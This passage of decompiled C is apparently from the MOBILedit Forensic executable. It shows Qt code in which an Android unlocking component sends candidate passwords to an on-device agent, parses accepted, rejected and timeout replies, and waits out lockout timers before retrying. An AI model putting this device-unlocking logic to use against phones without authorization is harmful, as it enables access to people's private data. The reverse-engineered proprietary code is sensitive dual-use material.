      return (ulonglong)pQVar7 & 0xffffffffffffff00;
    }
    local_f0 = QString::fromAscii_helper("%1/%2",5);
    iVar1 = *(int *)(local_f0 + 4);
    pQStack_90 = QString::data((QString *)&local_f0);
    local_98 = (longlong)iVar1;
    local_100 = QString::fromAscii_helper("unlockingStatus",0xf);
    iVar1 = *(int *)(local_100 + 4);
    pQStack_d8 = QString::data((QString *)&local_100);
    local_e8 = (undefined **)CONCAT71(local_e8._1_7_,2);
    local_e0 = (longlong)iVar1;
    local_b8 = (longlong)iVar1;
    pQStack_b0 = pQStack_d8;
    local_108 = QString::fromAscii_helper("/data/data/com.compelson.mefconnector",0x25);
    iVar1 = *(int *)(local_108 + 4);
    pQStack_a0 = QString::data((QString *)&local_108);
    local_58[0] = 2;
    local_88 = local_58;
    local_80 = &local_e8;
    local_78 = 0;
    local_68 = local_98;
    pQStack_60 = pQStack_90;
    local_a8 = (longlong)iVar1;
    local_50 = (longlong)iVar1;
    pQStack_48 = pQStack_a0;
    QtPrivate::argToQString(local_f8,&local_68,2,&local_88);
    QString::~QString((QString *)&local_108);
    QString::~QString((QString *)&local_100);
    local_res20 = uVar9 | 7;
    FUN_140301020(&local_e8);
    local_e8 = qdrvman::CByteArrayOutputStream::vftable;
    QByteArray::QByteArray(local_d0);
    FUN_1403bf260(param_1,local_f8,&local_e8);
    QByteArray::QByteArray(local_110,local_d0);
    uVar9 = 0xf;
    local_res20 = 0xf;
    QByteArray::~QByteArray(local_d0);
    FUN_140301040(&local_e8);
    QString::~QString(local_f8);
    QString::~QString((QString *)&local_f0);
    lVar5 = *param_2;
    lVar2 = *(longlong *)(lVar5 + 0x10);
    iVar1 = *(int *)(lVar5 + 4);
    for (pQVar8 = (QByteArray *)(lVar2 + lVar5);
        pQVar8 != (QByteArray *)(lVar2 + (longlong)iVar1 * 8 + lVar5); pQVar8 = pQVar8 + 8) {
      QByteArray::QByteArray(local_118,pQVar8);
      bVar3 = QByteArray::startsWith(local_110,local_118);
      if (bVar3) {
        QByteArray::~QByteArray(local_118);
        QByteArray::~QByteArray(local_110);
        return CONCAT71((int7)((ulonglong)extraout_RAX >> 8),1);
      }
      QByteArray::~QByteArray(local_118);
    }
    QByteArray::~QByteArray(local_110);
    Sleep(100);
  } while( true );
}


/* [VA: 0x1403c0fc0 | MOBILeditForensic.exe.c:607022] */
void * FUN_1403c0fc0(void *param_1,ulonglong param_2)

{
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403c0ff0 | MOBILeditForensic.exe.c:607033] */
void * FUN_1403c0ff0(void *param_1,ulonglong param_2)

{
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403c1020 | MOBILeditForensic.exe.c:607044] */
void * FUN_1403c1020(void *param_1,ulonglong param_2)

{
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403c1050 | MOBILeditForensic.exe.c:607055] */
void * FUN_1403c1050(void *param_1,ulonglong param_2)

{
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x1403c1080 | MOBILeditForensic.exe.c:607066] */
void FUN_1403c1080(longlong *param_1)

{
  if (param_1 != (longlong *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0001403c108d. Too many branches
                    // WARNING: Treating indirect jump as call
    (**(code **)(*param_1 + 0x10))(param_1,1);
    return;
  }
  return;
}


/* [VA: 0x1403c10a0 | MOBILeditForensic.exe.c:607080] */
void FUN_1403c10a0(longlong *param_1)

{
  if (param_1 != (longlong *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0001403c10ad. Too many branches
                    // WARNING: Treating indirect jump as call
    (**(code **)(*param_1 + 0x10))(param_1,1);
    return;
  }
  return;
}


/* [VA: 0x1403c10c0 | MOBILeditForensic.exe.c:607094] */
void FUN_1403c10c0(longlong *param_1)

{
  if (param_1 != (longlong *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0001403c10cd. Too many branches
                    // WARNING: Treating indirect jump as call
    (**(code **)(*param_1 + 0x10))(param_1,1);
    return;
  }
  return;
}


/* [VA: 0x1403c10e0 | MOBILeditForensic.exe.c:607108] */
void FUN_1403c10e0(longlong *param_1)

{
  if (param_1 != (longlong *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0001403c10ed. Too many branches
                    // WARNING: Treating indirect jump as call
    (**(code **)(*param_1 + 0x10))(param_1,1);
    return;
  }
  return;
}


/* [VA: 0x1403c1100 | MOBILeditForensic.exe.c:607122] */
void FUN_1403c1100(longlong param_1)

{
  undefined8 *puVar1;
  
  puVar1 = *(undefined8 **)(param_1 + 0x10);
  if (puVar1 != (undefined8 *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0001403c1111. Too many branches
                    // WARNING: Treating indirect jump as call
    (**(code **)*puVar1)(puVar1,1);
    return;
  }
  return;
}


/* [VA: 0x1403c1120 | MOBILeditForensic.exe.c:607139] */
void FUN_1403c1120(longlong param_1)

{
  undefined8 *puVar1;
  
  puVar1 = *(undefined8 **)(param_1 + 0x10);
  if (puVar1 != (undefined8 *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0001403c1131. Too many branches
                    // WARNING: Treating indirect jump as call
    (**(code **)*puVar1)(puVar1,1);
    return;
  }
  return;
}


/* [VA: 0x1403c1140 | MOBILeditForensic.exe.c:607156] */
void FUN_1403c1140(longlong param_1)

{
  undefined8 *puVar1;
  
  puVar1 = *(undefined8 **)(param_1 + 0x10);
  if (puVar1 != (undefined8 *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0001403c1151. Too many branches
                    // WARNING: Treating indirect jump as call
    (**(code **)*puVar1)(puVar1,1);
    return;
  }
  return;
}


/* [VA: 0x1403c1160 | MOBILeditForensic.exe.c:607173] */
void FUN_1403c1160(longlong param_1)

{
  undefined8 *puVar1;
  
  puVar1 = *(undefined8 **)(param_1 + 0x10);
  if (puVar1 != (undefined8 *)0x0) {
                    // WARNING: Could not recover jumptable at 0x0001403c1171. Too many branches
                    // WARNING: Treating indirect jump as call
    (**(code **)*puVar1)(puVar1,1);
    return;
  }
  return;
}


/* [VA: 0x1403c1180 | MOBILeditForensic.exe.c:607190] */
void FUN_1403c1180(longlong *param_1,undefined8 *param_2)

{
  int *piVar1;
  uint *puVar2;
  longlong lVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  uint uVar6;
  undefined8 *puVar7;
  longlong lVar8;
  uint uVar9;
  uint uVar10;
  
  puVar2 = (uint *)*param_1;
  uVar6 = puVar2[2] & 0x7fffffff;
  uVar10 = puVar2[1] + 1;
  if ((*puVar2 < 2) && (uVar10 <= uVar6)) {
    lVar3 = *param_1;
    puVar7 = (undefined8 *)
             ((longlong)*(int *)(lVar3 + 4) * 0x10 + *(longlong *)(lVar3 + 0x10) + lVar3);
    *puVar7 = 0;
    puVar7[1] = 0;
    if (param_2[1] != 0) {
      LOCK();
      piVar1 = (int *)(param_2[1] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    *puVar7 = *param_2;
    puVar7[1] = param_2[1];
  }
  else {
    if (param_2[1] != 0) {
      LOCK();
      piVar1 = (int *)(param_2[1] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    uVar4 = *param_2;
    uVar5 = param_2[1];
    if (uVar6 < uVar10) {
      uVar9 = *(int *)(*param_1 + 4) + 1;
    }
    else {
      uVar9 = *(uint *)(*param_1 + 8) & 0x7fffffff;
    }
    FUN_140385cb0(param_1,uVar9,-(uint)(uVar6 < uVar10) & 8);
    lVar3 = *param_1;
    lVar8 = (longlong)*(int *)(lVar3 + 4) * 0x10 + *(longlong *)(lVar3 + 0x10);
    *(undefined8 *)(lVar8 + lVar3) = uVar4;
    *(undefined8 *)(lVar8 + 8 + lVar3) = uVar5;
  }
  *(int *)(*param_1 + 4) = *(int *)(*param_1 + 4) + 1;
  return;
}


/* [VA: 0x1403c1260 | MOBILeditForensic.exe.c:607249] */
void FUN_1403c1260(longlong *param_1,undefined4 *param_2)

{
  uint *puVar1;
  longlong lVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  
  puVar1 = (uint *)*param_1;
  uVar3 = puVar1[2] & 0x7fffffff;
  uVar5 = puVar1[1] + 1;
  if ((1 < *puVar1) || (uVar3 < uVar5)) {
    if (uVar3 < uVar5) {
      uVar4 = *(int *)(*param_1 + 4) + 1;
    }
    else {
      uVar4 = *(uint *)(*param_1 + 8) & 0x7fffffff;
    }
    FUN_1403c3000(param_1,uVar4,-(uint)(uVar3 < uVar5) & 8);
  }
  lVar2 = *param_1;
  *(undefined4 *)(*(longlong *)(lVar2 + 0x10) + (longlong)*(int *)(lVar2 + 4) * 4 + lVar2) =
       *param_2;
  *(int *)(*param_1 + 4) = *(int *)(*param_1 + 4) + 1;
  return;
}


/* [VA: 0x14040e410 | MOBILeditForensic.exe.c:664465] */
undefined8 * FUN_14040e410(undefined8 *param_1,undefined8 *param_2,undefined4 param_3)

{
  int *piVar1;
  int iVar2;
  code *pcVar3;
  char cVar4;
  longlong *plVar5;
  longlong *plVar6;
  longlong lVar7;
  longlong *plVar8;
  QString local_res20 [8];
  undefined8 local_98;
  longlong *local_90;
  undefined8 local_68 [7];
  
  plVar8 = (longlong *)0x0;
  *param_1 = qunlocking::CAndroidDeviceBinaryCommunication::vftable;
  param_1[1] = 0;
  param_1[2] = 0;
  *(undefined4 *)(param_1 + 3) = param_3;
  *(undefined1 *)((longlong)param_1 + 0x1c) = 0;
  *(undefined2 *)((longlong)param_1 + 0x1e) = 0;
  QString::QString((QString *)(param_1 + 4));
  plVar5 = (longlong *)
           __RTDynamicCast(*param_2,0,&qsources::CSource::RTTI_Type_Descriptor,
                           &qsources::CDeviceSource::RTTI_Type_Descriptor,0);
  plVar6 = plVar8;
  if (plVar5 != (longlong *)0x0) {
    if (param_2[1] != 0) {
      LOCK();
      piVar1 = (int *)(param_2[1] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    plVar8 = (longlong *)param_2[1];
    plVar6 = plVar5;
  }
  if (plVar8 != (longlong *)0x0) {
    LOCK();
    *(int *)(plVar8 + 1) = (int)plVar8[1] + 1;
    UNLOCK();
    LOCK();
    plVar5 = plVar8 + 1;
    lVar7 = *plVar5;
    *(int *)plVar5 = (int)*plVar5 + -1;
    UNLOCK();
    if ((int)lVar7 == 1) {
      (**(code **)*plVar8)(plVar8);
      LOCK();
      piVar1 = (int *)((longlong)plVar8 + 0xc);
      iVar2 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar2 == 1) {
        (**(code **)(*plVar8 + 8))(plVar8);
      }
    }
  }
  param_1[1] = plVar6;
  plVar6 = (longlong *)param_1[2];
  param_1[2] = plVar8;
  if (plVar6 != (longlong *)0x0) {
    LOCK();
    plVar8 = plVar6 + 1;
    lVar7 = *plVar8;
    *(int *)plVar8 = (int)*plVar8 + -1;
    UNLOCK();
    if ((int)lVar7 == 1) {
      (**(code **)*plVar6)(plVar6);
      LOCK();
      piVar1 = (int *)((longlong)plVar6 + 0xc);
      iVar2 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar2 == 1) {
        (**(code **)(*plVar6 + 8))(plVar6);
      }
    }
  }
  plVar8 = (longlong *)param_1[1];
  cVar4 = '\0';
  if (plVar8 != (longlong *)0x0) {
    pcVar3 = *(code **)(*plVar8 + 0x248);
    plVar6 = FUN_140bd9e30(&local_98);
    lVar7 = FUN_140399190(plVar6);
    cVar4 = (*pcVar3)(plVar8,lVar7);
    if (local_90 != (longlong *)0x0) {
      LOCK();
      plVar8 = local_90 + 1;
      lVar7 = *plVar8;
      *(int *)plVar8 = (int)*plVar8 + -1;
      UNLOCK();
      if ((int)lVar7 == 1) {
        (**(code **)*local_90)(local_90);
        LOCK();
        piVar1 = (int *)((longlong)local_90 + 0xc);
        iVar2 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar2 == 1) {
          (**(code **)(*local_90 + 8))(local_90);
        }
      }
    }
  }
  if (cVar4 != '\0') {
    plVar8 = (longlong *)param_2[1];
    if (plVar8 != (longlong *)0x0) {
      LOCK();
      plVar6 = plVar8 + 1;
      lVar7 = *plVar6;
      *(int *)plVar6 = (int)*plVar6 + -1;
      UNLOCK();
      if ((int)lVar7 == 1) {
        (**(code **)*plVar8)(plVar8);
        LOCK();
        piVar1 = (int *)((longlong)plVar8 + 0xc);
        iVar2 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar2 == 1) {
          (**(code **)(*plVar8 + 8))(plVar8);
        }
      }
    }
    return param_1;
  }
  QString::QString(local_res20,"Only device is supported");
  FUN_14010a2a0(local_68,local_res20);
                    // WARNING: Subroutine does not return
  _CxxThrowException(local_68,(ThrowInfo *)&DAT_1434a1fe0);
}


/* [VA: 0x14040e620 | MOBILeditForensic.exe.c:664601] */
void FUN_14040e620(undefined8 *param_1)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  QTypedArrayData<> *local_res8;
  QJsonObject local_48 [16];
  QString local_38 [16];
  QJsonValue local_28 [32];
  
  *param_1 = qunlocking::CAndroidDeviceBinaryCommunication::vftable;
  if (*(short *)((longlong)param_1 + 0x1e) != 0) {
    QJsonObject::QJsonObject(local_48);
    QJsonValue::QJsonValue(local_28,"exit");
    local_res8 = QString::fromAscii_helper("action",6);
    QJsonObject::insert(local_48,local_38,(QJsonValue *)&local_res8);
    QString::~QString((QString *)&local_res8);
    QJsonValue::~QJsonValue(local_28);
    FUN_1404116c0((longlong)param_1,local_48);
    QJsonObject::~QJsonObject(local_48);
  }
  QString::~QString((QString *)(param_1 + 4));
  plVar4 = (longlong *)param_1[2];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return;
}


/* [VA: 0x14040e710 | MOBILeditForensic.exe.c:664650] */
undefined8 * FUN_14040e710(undefined8 *param_1,uint param_2)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  QTypedArrayData<> *local_res8;
  QJsonObject local_48 [16];
  QString local_38 [16];
  QJsonValue local_28 [32];
  
  *param_1 = qunlocking::CAndroidDeviceBinaryCommunication::vftable;
  if (*(short *)((longlong)param_1 + 0x1e) != 0) {
    QJsonObject::QJsonObject(local_48);
    QJsonValue::QJsonValue(local_28,"exit");
    local_res8 = QString::fromAscii_helper("action",6);
    QJsonObject::insert(local_48,local_38,(QJsonValue *)&local_res8);
    QString::~QString((QString *)&local_res8);
    QJsonValue::~QJsonValue(local_28);
    FUN_1404116c0((longlong)param_1,local_48);
    QJsonObject::~QJsonObject(local_48);
  }
  QString::~QString((QString *)(param_1 + 4));
  plVar4 = (longlong *)param_1[2];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  if ((param_2 & 1) != 0) {
    thunk_FUN_140e3676c(param_1);
  }
  return param_1;
}


/* [VA: 0x14040e830 | MOBILeditForensic.exe.c:664702] */
void FUN_14040e830(undefined8 param_1,QJsonObject *param_2,int *param_3)

{
  int iVar1;
  longlong lVar2;
  undefined8 *puVar3;
  QTypedArrayData<> *local_res18 [2];
  QJsonObject local_48 [16];
  QString local_38 [16];
  QJsonValue local_28 [32];
  
  QJsonObject::QJsonObject(local_48);
  if (*param_3 == 1) {
    QJsonValue::QJsonValue(local_28,"device");
    local_res18[0] = QString::fromAscii_helper("type",4);
    QJsonObject::insert(local_48,local_38,(QJsonValue *)local_res18);
    QString::~QString((QString *)local_res18);
  }
  else {
    if (*param_3 != 3) {
      lVar2 = FUN_1400e1f80();
      puVar3 = FUN_140565240(lVar2,local_res18,2,
                             "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AndroidDeviceBinaryCommunication.cpp"
                             ,0x14a);
      QTextStream::operator<<((QTextStream *)*puVar3,"Unsupported password option");
      if (local_res18[0] != (QTypedArrayData<> *)0x0) {
        (*(code *)**(undefined8 **)local_res18[0])(local_res18[0],1);
      }
      goto LAB_14040ea09;
    }
    QJsonValue::QJsonValue(local_28,"user");
    local_res18[0] = QString::fromAscii_helper("type",4);
    QJsonObject::insert(local_48,local_38,(QJsonValue *)local_res18);
    QString::~QString((QString *)local_res18);
    QJsonValue::~QJsonValue(local_28);
    iVar1 = QString::toInt((QString *)(param_3 + 2),(bool *)0x0,10);
    QJsonValue::QJsonValue(local_28,iVar1);
    local_res18[0] = QString::fromAscii_helper("uid",3);
    QJsonObject::insert(local_48,local_38,(QJsonValue *)local_res18);
    QString::~QString((QString *)local_res18);
  }
  QJsonValue::~QJsonValue(local_28);
  QJsonValue::QJsonValue(local_28,local_48);
  local_res18[0] = QString::fromAscii_helper("option",6);
  QJsonObject::insert(param_2,local_38,(QJsonValue *)local_res18);
  QString::~QString((QString *)local_res18);
  QJsonValue::~QJsonValue(local_28);
LAB_14040ea09:
  QJsonObject::~QJsonObject(local_48);
  return;
}


/* [VA: 0x14040ea30 | MOBILeditForensic.exe.c:664756] */
undefined4 *
FUN_14040ea30(longlong param_1,undefined4 *param_2,int *param_3,QJsonArray *param_4,void **param_5,
             QString *param_6)

{
  undefined2 uVar1;
  int iVar2;
  bool bVar3;
  ulong uVar4;
  QJsonValue *pQVar5;
  QString *pQVar6;
  undefined2 *puVar7;
  undefined8 uVar8;
  QJsonArray *pQVar9;
  longlong lVar10;
  undefined8 *puVar11;
  QTextStream *this;
  undefined8 in_stack_fffffffffffffee8;
  undefined4 uVar12;
  undefined4 in_stack_fffffffffffffefc;
  QTypedArrayData<> *local_e8;
  QTypedArrayData<> *local_e0;
  QString local_d8 [8];
  QTypedArrayData<> *local_d0;
  code *local_c8 [3];
  QMutex local_b0 [8];
  QJsonObject local_a8 [16];
  QJsonObject local_98 [16];
  QWaitCondition local_88 [8];
  QMutex *local_80;
  undefined8 *local_78;
  QMutex *local_70;
  QWaitCondition *pQStack_68;
  QChar local_58 [2];
  QChar local_56 [2];
  QChar local_54 [2];
  QChar local_52 [2];
  QTypedArrayData<> *local_50 [2];
  QString local_40 [8];
  QJsonValue local_38 [32];
  
  uVar12 = (undefined4)((ulonglong)in_stack_fffffffffffffee8 >> 0x20);
  puVar11 = (undefined8 *)0x0;
  QJsonObject::QJsonObject(local_98);
  QJsonValue::QJsonValue((QJsonValue *)&local_70,"check");
  local_e8 = QString::fromAscii_helper("action",6);
  QJsonObject::insert(local_98,(QString *)local_c8,(QJsonValue *)&local_e8);
  QString::~QString((QString *)&local_e8);
  QJsonValue::~QJsonValue((QJsonValue *)&local_70);
  FUN_14040e830(param_1,local_98,param_3);
  QJsonValue::QJsonValue((QJsonValue *)&local_70,param_4);
  local_e8 = QString::fromAscii_helper("password",8);
  QJsonObject::insert(local_98,(QString *)local_c8,(QJsonValue *)&local_e8);
  QString::~QString((QString *)&local_e8);
  QJsonValue::~QJsonValue((QJsonValue *)&local_70);
  FUN_1404116c0(param_1,local_98);
  FUN_14040ff30(param_1,local_a8,(longlong)param_5,0);
  local_50[0] = QString::fromAscii_helper("status",6);
  pQVar5 = (QJsonValue *)QJsonObject::value(local_a8,(QString *)local_38);
  QJsonValue::toString(pQVar5);
  QJsonValue::~QJsonValue(local_38);
  QString::~QString((QString *)local_50);
  bVar3 = QString::operator==(local_d8,"accepted");
  if (bVar3) {
    local_e8 = QString::fromAscii_helper("password",8);
    pQVar5 = (QJsonValue *)QJsonObject::value(local_a8,(QString *)local_c8);
    pQVar6 = (QString *)QJsonValue::toString(pQVar5);
    *param_2 = 0;
    QString::QString((QString *)(param_2 + 2),pQVar6);
    QString::~QString((QString *)&local_e0);
    QJsonValue::~QJsonValue((QJsonValue *)local_c8);
    pQVar6 = (QString *)&local_e8;
  }
  else {
    bVar3 = QString::operator==(local_d8,"rejected");
    if (bVar3) {
      pQVar6 = (QString *)QString::QString((QString *)&local_e0);
      *param_2 = 1;
      QString::QString((QString *)(param_2 + 2),pQVar6);
      pQVar6 = (QString *)&local_e0;
    }
    else {
      bVar3 = QString::operator==(local_d8,"timeout");
      if (bVar3) {
        local_d0 = QString::fromAscii_helper("milliseconds",0xc);
        pQVar5 = (QJsonValue *)QJsonObject::value(local_a8,(QString *)local_c8);
        uVar4 = QJsonValue::toInt(pQVar5,0);
        QJsonValue::~QJsonValue((QJsonValue *)local_c8);
        QString::~QString((QString *)&local_d0);
        if (param_6 == (QString *)0x0) {
          if (((int)uVar4 < 0xea61) && (uVar4 != 0xffffffff)) {
            QMutex::QMutex(local_b0);
            local_80 = local_b0;
            QMutex::lock(local_b0);
            local_80 = (QMutex *)((ulonglong)local_80 | 1);
            QWaitCondition::QWaitCondition(local_88);
            local_70 = local_b0;
            pQStack_68 = local_88;
            local_c8[0] = FUN_1405667f0;
            local_78 = (undefined8 *)FUN_140e361a4(0x20);
            if (local_78 != (undefined8 *)0x0) {
              *(undefined4 *)local_78 = 1;
              local_78[1] = FUN_14040fec0;
              local_78[2] = local_70;
              local_78[3] = pQStack_68;
              puVar11 = local_78;
            }
            QObject::connectImpl
                      ((QObject *)&local_e8,param_5,(QObject *)local_c8,param_5,
                       (QSlotObjectBase *)0x0,(ConnectionType)puVar11,
                       (int *)CONCAT44(in_stack_fffffffffffffefc,1),(QMetaObject *)0x0);
            if (*(char *)(param_5 + 2) == '\0') {
              QWaitCondition::wait(local_88,local_b0,uVar4);
            }
            QObject::disconnect((Connection *)&local_e8);
            if (*(char *)(param_5 + 2) == '\0') {
              local_e0 = QString::fromAscii_helper("remaining",9);
              pQVar5 = (QJsonValue *)QJsonObject::value(local_a8,(QString *)local_38);
              pQVar9 = (QJsonArray *)QJsonValue::toArray(pQVar5);
              FUN_14040ea30(param_1,param_2,param_3,pQVar9,param_5,(QString *)0x0);
              QJsonArray::~QJsonArray((QJsonArray *)local_c8);
              QJsonValue::~QJsonValue(local_38);
              QString::~QString((QString *)&local_e0);
              QMetaObject::Connection::~Connection((Connection *)&local_e8);
              QWaitCondition::~QWaitCondition(local_88);
              QMutexLocker::~QMutexLocker((QMutexLocker *)&local_80);
              QMutex::~QMutex(local_b0);
            }
            else {
              pQVar6 = (QString *)QString::QString((QString *)local_c8);
              *param_2 = 2;
              QString::QString((QString *)(param_2 + 2),pQVar6);
              QString::~QString((QString *)local_c8);
              QMetaObject::Connection::~Connection((Connection *)&local_e8);
              QWaitCondition::~QWaitCondition(local_88);
              QMutexLocker::~QMutexLocker((QMutexLocker *)&local_80);
              QMutex::~QMutex(local_b0);
            }
            goto LAB_14040f1b7;
          }
        }
        else {
          if (uVar4 == 0xffffffff) {
            QCoreApplication::translate
                      ((char *)&local_d0,"CAndroidDeviceBinaryCommunication","Timeout reached",0);
            QString::operator=(param_6,(QString *)&local_d0);
            pQVar6 = (QString *)&local_d0;
          }
          else {
            iVar2 = ((int)uVar4 / 1000) / 0x3c;
            QCoreApplication::translate
                      ((char *)&local_e0,"CAndroidDeviceBinaryCommunication","Next attempt in %1",
                       0x41cece28);
            puVar7 = (undefined2 *)QChar::QChar(local_58,0x20);
            uVar1 = *puVar7;
            local_d0 = QString::fromAscii_helper("%1:%2:%3",8);
            puVar7 = (undefined2 *)QChar::QChar(local_56,0x20);
            uVar8 = CONCAT44(uVar12,10);
            pQVar6 = (QString *)
                     QString::arg((QString *)&local_d0,local_c8,iVar2 / 0x3c,0,uVar8,*puVar7);
            uVar12 = (undefined4)((ulonglong)uVar8 >> 0x20);
            puVar7 = (undefined2 *)QChar::QChar(local_54,'0');
            uVar8 = CONCAT44(uVar12,10);
            pQVar6 = (QString *)QString::arg(pQVar6,&local_78,iVar2 % 0x3c,2,uVar8,*puVar7);
            uVar12 = (undefined4)((ulonglong)uVar8 >> 0x20);
            puVar7 = (undefined2 *)QChar::QChar(local_52,'0');
            uVar8 = QString::arg(pQVar6,&local_70,((int)uVar4 / 1000) % 0x3c,2,CONCAT44(uVar12,10),
                                 *puVar7);
            pQVar6 = (QString *)QString::arg((QString *)&local_e0,local_40,uVar8,0,uVar1);
            QString::operator=(param_6,pQVar6);
            QString::~QString(local_40);
            QString::~QString((QString *)&local_70);
            QString::~QString((QString *)&local_78);
            QString::~QString((QString *)local_c8);
            QString::~QString((QString *)&local_d0);
            pQVar6 = (QString *)&local_e0;
          }
          QString::~QString(pQVar6);
        }
        pQVar6 = (QString *)QString::QString((QString *)local_c8);
        *param_2 = 3;
      }
      else {
        lVar10 = FUN_1400e1f80();
        puVar11 = FUN_140565240(lVar10,&local_78,2,
                                "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AndroidDeviceBinaryCommunication.cpp"
                                ,0x182);
        this = QTextStream::operator<<((QTextStream *)*puVar11,"Check password failed: ");
        local_e0 = QString::fromAscii_helper("reason",6);
        pQVar5 = (QJsonValue *)QJsonObject::value(local_a8,(QString *)&local_70);
        pQVar6 = (QString *)QJsonValue::toString(pQVar5);
        QTextStream::operator<<(this,pQVar6);
        QString::~QString((QString *)local_c8);
        QJsonValue::~QJsonValue((QJsonValue *)&local_70);
        QString::~QString((QString *)&local_e0);
        if (local_78 != (undefined8 *)0x0) {
          (**(code **)*local_78)(local_78,1);
        }
        pQVar6 = (QString *)QString::QString((QString *)local_c8);
        *param_2 = 2;
      }
      QString::QString((QString *)(param_2 + 2),pQVar6);
      pQVar6 = (QString *)local_c8;
    }
  }
  QString::~QString(pQVar6);
LAB_14040f1b7:
  QString::~QString(local_d8);
  QJsonObject::~QJsonObject(local_a8);
  QJsonObject::~QJsonObject(local_98);
  return param_2;
}


/* [VA: 0x14040f200 | MOBILeditForensic.exe.c:664971] */
undefined4 *
FUN_14040f200(longlong param_1,undefined4 *param_2,int *param_3,QListData *param_4,void **param_5,
             QString *param_6)

{
  undefined8 uVar1;
  QString *pQVar2;
  QString *pQVar3;
  QJsonArray local_40 [16];
  QJsonValue local_30 [24];
  
  uVar1 = FUN_1404101f0(param_1,(longlong)param_5);
  if ((char)uVar1 == '\0') {
    *param_2 = 0;
    QString::QString((QString *)(param_2 + 2));
  }
  else {
    QJsonArray::QJsonArray(local_40);
    pQVar2 = (QString *)QListData::begin(param_4);
    pQVar3 = (QString *)QListData::end(param_4);
    for (; pQVar2 != pQVar3; pQVar2 = pQVar2 + 8) {
      QJsonValue::QJsonValue(local_30,pQVar2);
      QJsonArray::append(local_40,local_30);
      QJsonValue::~QJsonValue(local_30);
    }
    FUN_14040ea30(param_1,param_2,param_3,local_40,param_5,param_6);
    QJsonArray::~QJsonArray(local_40);
  }
  return param_2;
}


/* [VA: 0x14040f310 | MOBILeditForensic.exe.c:665004] */
void FUN_14040f310(undefined8 param_1,Data *param_2)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  longlong *plVar4;
  Data *pDVar5;
  
  pDVar5 = param_2 + (longlong)*(int *)(param_2 + 0xc) * 8 + 0x10;
  iVar2 = *(int *)(param_2 + 8);
  do {
    do {
      if (param_2 + (longlong)iVar2 * 8 + 0x10 == pDVar5) {
                    // WARNING: Could not recover jumptable at 0x00014040f3e7. Too many branches
                    // WARNING: Treating indirect jump as call
        QListData::dispose(param_2);
        return;
      }
      pDVar5 = pDVar5 + -8;
      plVar4 = *(longlong **)pDVar5;
    } while (plVar4 == (longlong *)0x0);
    QByteArray::~QByteArray((QByteArray *)(plVar4 + 5));
    QDateTime::~QDateTime((QDateTime *)(plVar4 + 4));
    QDateTime::~QDateTime((QDateTime *)(plVar4 + 3));
    QDateTime::~QDateTime((QDateTime *)(plVar4 + 2));
    QString::~QString((QString *)(plVar4 + 1));
    iVar3 = *(int *)(*plVar4 + 0x10);
    if (iVar3 == 0) {
LAB_14040f3ad:
      QHashData::free_helper((QHashData *)*plVar4,(_func_void_Node_ptr *)&DAT_140127f10);
    }
    else if (iVar3 != -1) {
      LOCK();
      piVar1 = (int *)(*plVar4 + 0x10);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) goto LAB_14040f3ad;
    }
    thunk_FUN_140e3676c(plVar4);
  } while( true );
}



undefined8
FUN_14040f3f0(longlong param_1,QString *param_2,undefined8 param_3,QString *param_4,
             undefined8 param_5,longlong *param_6,QByteArray *param_7,QByteArray *param_8,
             longlong param_9)

{
  char cVar1;
  undefined8 *puVar2;
  undefined8 *puVar3;
  undefined8 *puVar4;
  bool bVar5;
  undefined8 uVar6;
  QByteArray *pQVar7;
  QString *pQVar8;
  QJsonValue *pQVar9;
  longlong lVar10;
  undefined8 *puVar11;
  QTextStream *this;
  QTypedArrayData<> *local_c8;
  QTypedArrayData<> *local_c0;
  basic_string<> local_b8 [8];
  undefined8 *local_b0;
  QJsonValue local_a8 [24];
  QString local_90 [16];
